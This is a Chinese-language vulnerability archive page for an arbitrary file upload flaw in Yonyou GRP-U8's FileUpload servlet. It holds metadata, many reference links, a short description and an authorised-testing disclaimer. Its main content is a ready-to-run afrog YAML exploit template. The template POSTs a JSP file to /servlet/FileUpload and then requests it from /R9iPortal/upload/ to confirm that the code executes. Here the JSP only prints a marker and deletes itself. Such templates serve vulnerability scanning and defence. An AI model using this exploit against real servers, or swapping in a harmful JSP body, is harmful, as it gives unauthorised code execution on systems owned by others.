---
title: 'yonyou-grp-u8-fileupload: 用友 GRP U8 FileUpload存在任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友GRP-U8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/NGMnJjDupKBy0xtKGI_9beQO9ESU7kp7hfnaBv79wzhV0BkwxDj99WGZVKkRx0_ZxHoTY0HckNP_HlPROMHCNBijzqCUx3KBxHmX2XwzXcVSNfnM3skWYy-mira5q_G4JTs_joYHwg
references:
- https://www.cnblogs.com/pursue-security/p/17685037.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BGRP-U8-FileUpload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://blog.csdn.net/m0_73334898/article/details/142771417
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-GRP-U8-UploadFileData-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cloud.baidu.com/article/2773426
- https://cn-sec.com/archives/2262885.html
- https://cn-sec.com/archives/2334543.html
- http://cn-sec.com/archives/2902480.html
- https://lmboke.com/archives/yong-you-grp-u8-fileupload-wen-jian-shang-chuan-lou-dong
- https://github.com/xanszZZ/YY_upfile
---

# yonyou-grp-u8-fileupload: 用友 GRP U8 FileUpload存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NGMnJjDupKBy0xtKGI_9beQO9ESU7kp7hfnaBv79wzhV0BkwxDj99WGZVKkRx0_ZxHoTY0HckNP_HlPROMHCNBijzqCUx3KBxHmX2XwzXcVSNfnM3skWYy-mira5q_G4JTs_joYHwg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友GRP-U8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友 GRP-U8 FileUpload接口存在任意文件上传漏洞，攻击者通过漏洞可以获取服务器权限。faofa: "用友GRP-U8"

## PoC

```yaml
id: yonyou-grp-u8-fileupload

info:
  name: 用友 GRP U8 FileUpload存在任意文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    用友 GRP-U8 FileUpload接口存在任意文件上传漏洞，攻击者通过漏洞可以获取服务器权限。
    faofa: "用友GRP-U8"
  references:
    - https://mp.weixin.qq.com/s/SFP8djDK-je1IzINSG3Ltw
  tags: yonyou,fileupload
  created: 2025/02/24

set:
  rboundary: randomLowercase(8)
  filename2: randomLowercase(8)
  exp: randomLowercase(18)
rules:
  r0:
    request:
      method: POST
      path: /servlet/FileUpload?fileName={{filename2}}.jsp&actionID=update
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: |
        <% out.println("{{exp}}"); new java.io.File(application.getRealPath(request.getServletPath())).delete(); %>
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /R9iPortal/upload/{{filename2}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(exp))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yonyou-grp-u8-fileupload-用友-grp-u8-fileupload存在任意文件上传漏洞.yaml`](../../pocs/2025/2025_yonyou-grp-u8-fileupload-用友-grp-u8-fileupload存在任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-fileupload.yaml
- https://www.cnblogs.com/pursue-security/p/17685037.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BGRP-U8-FileUpload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://blog.csdn.net/m0_73334898/article/details/142771417
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-GRP-U8-UploadFileData-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cloud.baidu.com/article/2773426
- https://cn-sec.com/archives/2262885.html
- https://cn-sec.com/archives/2334543.html
- http://cn-sec.com/archives/2902480.html
- https://lmboke.com/archives/yong-you-grp-u8-fileupload-wen-jian-shang-chuan-lou-dong
- https://github.com/xanszZZ/YY_upfile
